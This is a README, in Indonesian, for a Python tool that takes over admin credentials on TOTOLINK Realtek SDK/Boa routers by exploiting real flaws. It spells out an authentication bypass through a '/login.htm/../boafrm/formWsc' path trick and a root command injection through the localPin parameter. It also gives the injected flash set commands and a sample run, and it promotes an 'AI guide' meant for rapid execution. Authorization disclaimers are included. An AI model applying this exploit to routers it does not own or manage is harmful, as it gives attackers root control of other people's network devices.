# TOTOLINK Realtek SDK/Boa: Admin Credential Reset

Tool CLI untuk mengatur ulang **username dan password admin** router TOTOLINK berbasis Realtek SDK/Boa tanpa reset fisik. Saat dijalankan, tool menanyakan **IP tujuan**, lalu otomatis membuat kredensial baru, menerapkannya, dan memverifikasi login.

Repo ini sekaligus menjadi catatan teknis dan panduan untuk AI di masa depan:

- [`docs/AI-GUIDE.md`](docs/AI-GUIDE.md) - playbook lengkap agar AI bisa langsung memahami kasus ini dan mengeksekusi dengan cepat.
- [`docs/FINDINGS.md`](docs/FINDINGS.md) - ringkasan temuan dan bukti dari pengujian pada perangkat nyata (tanpa kredensial).
- [`docs/FLOW.md`](docs/FLOW.md) - urutan request/response exploit.

> **Diuji end-to-end pada:** TOTOLINK **N355RT-Ad**, firmware **V1.0.0-B20230804.1835** (`Boa/0.94.14rc21`).
>
> **Gunakan hanya pada router yang Anda miliki atau berwenang untuk dikelola.**

## Fitur

- Menanyakan **IP tujuan router** saat dijalankan (tanpa argumen).
- Membuat otomatis username (`admin` + 4 digit) dan password acak 14 karakter alfanumerik; bisa dioverride lewat `--username` / `--password`.
- Auth bypass `POST /login.htm/../boafrm/formWsc` + command injection parameter `localPin` untuk menjalankan `flash set` sebagai root.
- Mengubah `USER_NAME`, `USER_PASSWORD`, `DEF_USER_NAME`, dan `DEF_USER_PASSWORD`.
- Verifikasi login otomatis lewat API `formLogin` (respons kosong = sukses).
- Fallback `sessionCheck` otomatis bila IP Anda sudah terautentikasi (HTTP 403).
- Opsi `--wps-pin` untuk memulihkan PIN WPS (lihat bagian Catatan).
- Tanpa dependensi eksternal: Python 3.8+ (stdlib saja).
- Semua request hanya ke IP target; tidak ada telemetri.

## Kebutuhan

- Linux/macOS dengan Python 3.8+.
- Komputer terhubung ke jaringan router (port HTTP 80 terbuka).
- Otorisasi dari pemilik perangkat (atau Anda teknisi yang berwenang).

## Cara Pakai

```bash
git clone git@github.com:<akun>/totolink-boa-credential-reset.git
cd totolink-boa-credential-reset
./totolink-reset
```

Contoh sesi:

```text
TOTOLINK Realtek SDK/Boa - Admin Credential Reset v1.0.0
Gunakan hanya pada perangkat yang Anda miliki atau berwenang untuk dikelola.

IP tujuan router: 192.168.0.1
Target        : http://192.168.0.1:80/
Username baru : admin4821
Password baru : 7Kd9mQ2xTn4vBc

Target terdeteksi: TOTOLINK (server: Boa/0.94.14rc21)

[1/4] flash set USER_NAME ...
        OK
[2/4] flash set USER_PASSWORD ...
        OK
[3/4] flash set DEF_USER_NAME ...
        OK
[4/4] flash set DEF_USER_PASSWORD ...
        OK
[verifikasi] Login dengan kredensial baru ...
[verifikasi] Login berhasil (percobaan ke-1).

=== BERHASIL ===
URL      : http://192.168.0.1:80/
Username : admin4821
Password : 7Kd9mQ2xTn4vBc
Simpan kredensial ini dengan aman; jangan disimpan di repo.
```

> Catatan: kredensial di atas hanya contoh. Kredensial asli yang dihasilkan tool tidak dikirim ke mana pun.

### Opsi CLI

| Opsi | Keterangan |
|---|---|
| `--ip <ip>` | IP/host router. Jika tidak diisi, tool menanyakan saat dijalankan. |
| `--port <port>` | Port HTTP router (default 80). |
| `--username <nama>` | Username baru (1-15 huruf/angka). Default: dibuat otomatis. |
| `--password <pw>` | Password baru (6-15 huruf/angka). Default: dibuat otomatis. |
| `--wps-pin <8 digit>` | PIN WPS yang dipasang kembali selama proses (opsional). |
| `--dry-run` | Tampilkan rencana tanpa menghubungi router. |
| `--quiet` | Kurangi output progres. |
| `--timeout <dtk>` | Timeout request dasar dalam detik (default 10). |
| `--wait <dtk>` | Batas waktu menunggu router siap dalam detik (default 180). |
| `--version` | Tampilkan versi tool. |

Contoh mode otomatis:

```bash
./totolink-reset --ip 192.168.0.1 --wps-pin 12345670
```

## Cara Kerja (ringkas)

1. **Auth bypass.** Request `POST /login.htm/../boafrm/<handler>` dikirim dengan path mentah (tanpa normalisasi `..`). Boa mencocokkan prefix `/login.htm` yang di-allowlist, lalu dispatcher-nya menemukan substring `/boafrm/` dan memanggil handler. Request langsung ke `/boafrm/...` tanpa sesi akan diarahkan ke halaman login (302).
2. **Command injection.** Handler `formWsc` membentuk perintah `flash set HW_WLAN0_WSC_PIN <localPin>` lalu menjalankannya lewat `system()` sebagai root. Nilai `localPin` berisi `1;<perintah>;#` sehingga perintah kita ikut dieksekusi. Buffer perintah di firmware yang diuji berukuran 100 byte, jadi payload dijaga tetap pendek.
3. **Set kredensial.** Tool menjalankan `flash set USER_NAME <username>`, `flash set USER_PASSWORD <password>`, dan varian `DEF_*`. Nilai password yang diberikan ke `flash set` adalah password efektif yang nanti dipakai login; `flash get` menampilkan bentuk hash/terenkode.
4. **Verifikasi.** Tool login lewat `POST /boafrm/formLogin` (`topicurl: setting/setUserLogin`). Respons HTTP 200 dengan body kosong berarti sukses; `lgerr6` berarti username salah; `lgerr8` berarti password salah.
5. **Fallback 403.** Jika IP Anda sudah punya sesi login, handler akan membalas `403 Your client does not have permission to change the settings`. Tool mengambil token `sessionCheck` dari halaman `/logout.htm` (atau `/password.htm`) dan mengulang request dengan field `sessionCheck=<token>`.

Detail teknis lengkap ada di [`docs/AI-GUIDE.md`](docs/AI-GUIDE.md).

## Batasan & Catatan

- Diuji pada **TOTOLINK N355RT-Ad V1.0.0-B20230804.1835**. Model/firmware lain berbasis Realtek SDK/Boa mungkin kompatibel, tetapi bisa berbeda (nama handler, ukuran buffer, letak variabel flash). Gunakan `--dry-run` dan baca `docs/AI-GUIDE.md` sebelum mencoba di perangkat lain.
- Eksploit menimpa `HW_WLAN0_WSC_PIN` dengan token awal payload. Tanpa `--wps-pin`, nilai menjadi `1` (WPS PIN tidak valid). Gunakan `--wps-pin <8 digit>` (misalnya PIN WPS di label router) untuk memulihkannya.
- Setelah verifikasi berhasil, IP Anda terdaftar sebagai sesi login (sekitar 10 menit). Itu normal. Jika tool dijalankan ulang segera dari IP yang sama, fallback `sessionCheck` dipakai. Jika sesi sudah tidak valid, tunggu sesi kedaluwarsa atau reboot router.
- Tool tidak menyimpan kredensial ke disk. Jangan menaruh kredensial asli di repo, issue, atau log publik.
- Eksploit ini memanfaatkan kerentanan nyata (auth bypass + command injection). Perangkat tetap rentan setelah kredensial diganti; pertimbangkan update firmware atau membatasi akses manajemen.

## Testing

```bash
python3 -m py_compile totolink_reset.py
python3 -m unittest discover -s tests -v
./totolink-reset --version
./totolink-reset --ip 192.0.2.10 --username testadmin --password TestPass123 --dry-run
```

CI GitHub Actions menjalankan compile check, unit test (termasuk fake router untuk alur fresh dan fallback 403), dan dry-run CLI.

## Struktur

```text
totolink-reset                     wrapper executable
totolink_reset.py                  CLI + klien HTTP (stdlib)
docs/AI-GUIDE.md                   panduan eksekusi untuk AI
docs/FINDINGS.md                   catatan temuan & bukti (tanpa kredensial)
docs/FLOW.md                       urutan request/response
tests/test_totolink_reset.py       unit test + fake router
.github/workflows/test.yml         CI
CHANGELOG.md, SECURITY.md, NOTICE.md, LICENSE
```

## Lisensi & Kredit

GPL-2.0 (lihat `LICENSE`). Struktur repo terinspirasi dari
[`dodyas29/tplink-wr840n-v6.20-openwrt-installer`](https://github.com/dodyas29/tplink-wr840n-v6.20-openwrt-installer).
Referensi riset kerentanan keluarga TOTOLINK Realtek SDK/Boa tercantum di `docs/AI-GUIDE.md` dan `NOTICE.md`.
